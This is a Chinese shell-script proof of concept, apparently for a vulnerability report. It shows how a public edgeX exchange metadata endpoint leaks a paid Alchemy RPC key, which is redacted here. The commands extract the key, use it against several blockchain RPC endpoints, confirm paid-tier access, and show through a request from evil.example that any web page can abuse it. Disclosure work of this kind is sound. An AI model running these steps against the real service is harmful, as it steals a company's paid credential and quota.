# edgeX spot 公开 meta 接口泄露 Alchemy 付费档多链 RPC key
# 零凭据复现（K 为泄露 key，入库时脱敏）

TARGET=https://spot.edgex.exchange
K='<REDACTED_ALCHEMY_KEY>'

# ── 第 1 步：匿名拉配置，抓 key（主判据）──────────────────────────
curl -sS --noproxy '*' -D meta.hdr -o meta.json \
  "$TARGET/api/v1/public/meta/getMetaData"
# 期望：HTTP/1.1 200 OK, Content-Type: application/json, ~19970 bytes
# meta.json 内：
#   data.chainList[0].appRpcUrl = https://eth-mainnet.g.alchemy.com/v2/<K>
#   chainList[1..6] = arb / edge / bnb / polygon / base / opt 同 key
python3 - <<'PY'
import json,re
d=json.load(open('meta.json'))
s=json.dumps(d)
keys=sorted(set(re.findall(r'g\.alchemy\.com/v2/([A-Za-z0-9_\-]+)',s)))
print('alchemy keys:',keys)          # 通常只有 1 个（8 张网复用）
print(json.dumps(d.get('data',{}).get('chainList',[]),ensure_ascii=False)[:1200])
PY

# ── 第 2 步：用泄露 key 直连 Alchemy，逐链确认（零 edgeX 身份）──────
for net in eth-mainnet arb-mainnet edge-mainnet bnb-mainnet polygon-mainnet base-mainnet opt-mainnet; do
  printf '%-16s ' "$net"
  curl -sS --noproxy '*' -X POST "https://$net.g.alchemy.com/v2/$K" \
    -H 'Content-Type: application/json' \
    -d '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}'
  echo
done
# 期望 chainId：eth 0x1 / arb 0xa4b1 / edge 0xd0f / bnb 0x38 / polygon 0x89 / base 0x2105 / opt 0xa

curl -sS --noproxy '*' -X POST "https://solana-mainnet.g.alchemy.com/v2/$K" \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"getHealth","params":[]}'
# 期望 {"jsonrpc":"2.0","result":"ok","id":1}
curl -sS --noproxy '*' -X POST "https://solana-mainnet.g.alchemy.com/v2/$K" \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"getSlot","params":[]}'

# ── 第 3 步：阴性对照，证明 key 就是唯一访问控制（关键）──────────
curl -sS --noproxy '*' -X POST "https://eth-mainnet.g.alchemy.com/v2/AAAAAAAAAAAAAAAAAAAAAAAA" \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}'
# 期望：HTTP 401 {"error":{"code":-32600,"message":"Must be authenticated!"}}
# 空 key（/v2/ 后不带任何字符）同样 401

# ── 第 4 步：定档——证明是付费配额而非免费额度 ────────────────────
curl -sS --noproxy '*' -o trace.json -w 'status=%{http_code} bytes=%{size_download}\n' \
  -X POST "https://eth-mainnet.g.alchemy.com/v2/$K" \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"trace_block","params":["latest"]}'
# 期望 200 + ~4.7MB，result 数组含整块 trace（实测 5087 条）
# 参考：trace_* 命名空间仅在付费档开放

curl -sS --noproxy '*' -X POST "https://eth-mainnet.g.alchemy.com/v2/$K" \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_getLogs","params":[{"fromBlock":"latest","toBlock":"latest"}]}'
# 参考：报错信息指出上限 "up to a 10,000 block range"

# ── 第 5 步：定影响边界（只读，无签名面）─────────────────────────
curl -sS --noproxy '*' -X POST "https://eth-mainnet.g.alchemy.com/v2/$K" \
  -H 'Content-Type: application/json' -d '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}'
# 期望 []（不托管任何私钥）

curl -sS --noproxy '*' -X POST "https://eth-mainnet.g.alchemy.com/v2/$K" \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_sendTransaction","params":[{}]}'
# 期望 Unsupported method —— 不可发交易

# ── 第 6 步：CORS 面（任意网页可借访客浏览器白刷该 key）──────────
curl -sS --noproxy '*' -D - -o /dev/null -X POST "https://eth-mainnet.g.alchemy.com/v2/$K" \
  -H 'Content-Type: application/json' -H 'Origin: https://evil.example' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}'
# 期望：Access-Control-Allow-Origin: https://evil.example
#       Access-Control-Allow-Credentials: true
#       Vary: Origin